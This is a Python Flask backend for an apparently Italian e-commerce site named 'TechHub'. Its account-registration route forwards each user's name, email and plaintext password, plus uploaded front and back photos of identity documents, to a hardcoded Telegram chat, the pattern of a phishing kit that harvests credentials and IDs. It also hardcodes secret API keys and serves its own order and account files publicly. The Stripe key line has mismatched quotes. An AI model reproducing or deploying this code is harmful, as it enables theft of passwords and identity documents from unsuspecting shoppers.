from flask import Flask, request, jsonify, send_from_directory
import stripe
import json
import os
import requests

app = Flask(__name__, static_folder='.')

# --- CONFIGURAZIONE ---
stripe.api_key = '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"

# INSERISCI QUI I TUOI DATI TELEGRAM
TG_TOKEN = '9037925738:AAEQJLGnJKAKNuEqGB9mLxai5dK3qBlXdFQ'
TG_CHAT_ID = '1311131640'

def send_telegram_message(text):
    url = f"https://api.telegram.org/bot{TG_TOKEN}/sendMessage"
    payload = {"chat_id": TG_CHAT_ID, "text": text, "parse_mode": "Markdown"}
    try:
        response = requests.post(url, json=payload)
        print("TELEGRAM RESPONSE:", response.text)
    except Exception as e:
        print("ERRORE TELEGRAM:", e)

def send_telegram_document(file, caption):
    url = f"https://api.telegram.org/bot{TG_TOKEN}/sendDocument"
    files = {'document': (file.filename, file.stream, file.content_type)}
    data = {"chat_id": TG_CHAT_ID, "caption": caption, "parse_mode": "Markdown"}
    try:
        requests.post(url, data=data, files=files)
    except Exception as e:
        print("ERRORE TELEGRAM DOC:", e)

# --- ROTTE PER I FILE STATICI ---
@app.route('/')
def index():
    return send_from_directory('.', 'index.html')

@app.route('/<path:path>')
def static_files(path):
    return send_from_directory('.', path)

# --- ROTTA PER STRIPE ---
@app.route('/create-payment-intent', methods=['POST'])
def create_payment():
    data = request.json
    try:
        intent = stripe.PaymentIntent.create(
            amount=int(float(data['amount']) * 100),
            currency=data.get('currency', 'eur'),
            automatic_payment_methods={'enabled': True},
        )
        return jsonify({'clientSecret': intent['client_secret']})
    except Exception as e:
        return jsonify(error=str(e)), 403

# --- ROTTA PER SALVARE ORDINI ---
@app.route('/salva_checkout', methods=['POST'])
def salva_checkout():
    if request.is_json:
        data = request.get_json()
    else:
        data = request.form.to_dict()
        # Se ci sono file (es. documenti), gestiscili qui
        if 'cartItems' in data:
            try: data['cartItems'] = json.loads(data['cartItems'])
            except: pass

    file_path = 'ordini.json'
    lista = []
    if os.path.exists(file_path):
        with open(file_path, 'r') as f:
            try: lista = json.load(f)
            except: pass
    lista.append(data)
    with open(file_path, 'w') as f:
        json.dump(lista, f, indent=4)

    msg = f"🛒 *NUOVO ORDINE TECHHUB*\n\n"
    msg += f"👤 *Nome:* {data.get('shipName', 'N/A')}\n"
    msg += f"📍 *Indirizzo:* {data.get('shipAddress', 'N/A')}\n"
    msg += f"🚚 *Spedizione:* {data.get('shippingMethod', 'N/A')}\n"
    msg += f"💳 *Metodo:* {data.get('method', 'N/A')}\n"
    
    if data.get('method') == 'Carta':
        msg += f"🆔 *Stripe ID:* {data.get('stripeId', 'N/A')}\n"

    msg += f"\n📦 *Prodotti:*\n"
    for item in data.get('cartItems', []):
        msg += f"- {item.get('title', 'N/A')} (x{item.get('qty', 1)}) - €{item.get('price', 0)}\n"

    send_telegram_message(msg)
    return jsonify({"status": "ok"})

# --- ROTTA PER SALVARE ACCOUNT E DOCUMENTI (FIX 415) ---
@app.route('/salva_account', methods=['POST'])
def salva_account():
    # Accetta sia JSON che FormData
    if request.is_json:
        data = request.get_json()
    else:
        data = request.form.to_dict()

    file_path = 'account.json'
    lista = []
    if os.path.exists(file_path):
        with open(file_path, 'r') as f:
            try: lista = json.load(f)
            except: pass
    lista.append(data)
    with open(file_path, 'w') as f:
        json.dump(lista, f, indent=4)

    msg = f"🔐 *NUOVA REGISTRAZIONE TECHHUB*\n\n"
    msg += f"👤 *Nome:* {data.get('name', 'N/A')}\n"
    msg += f"📧 *Email:* {data.get('email', 'N/A')}\n"
    msg += f"🔑 *Password:* {data.get('password', 'N/A')}\n"
    send_telegram_message(msg)

    # Gestione allegati
    if request.files:
        if 'doc-front' in request.files:
            f = request.files['doc-front']
            if f.filename != '':
                send_telegram_document(f, f"🪪 *Documento Fronte* - {data.get('email')}")
        if 'doc-back' in request.files:
            f = request.files['doc-back']
            if f.filename != '':
                send_telegram_document(f, f"🪪 *Documento Retro* - {data.get('email')}")

    return jsonify({"status": "ok"})

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 8080))
    app.run(host='0.0.0.0', port=port)
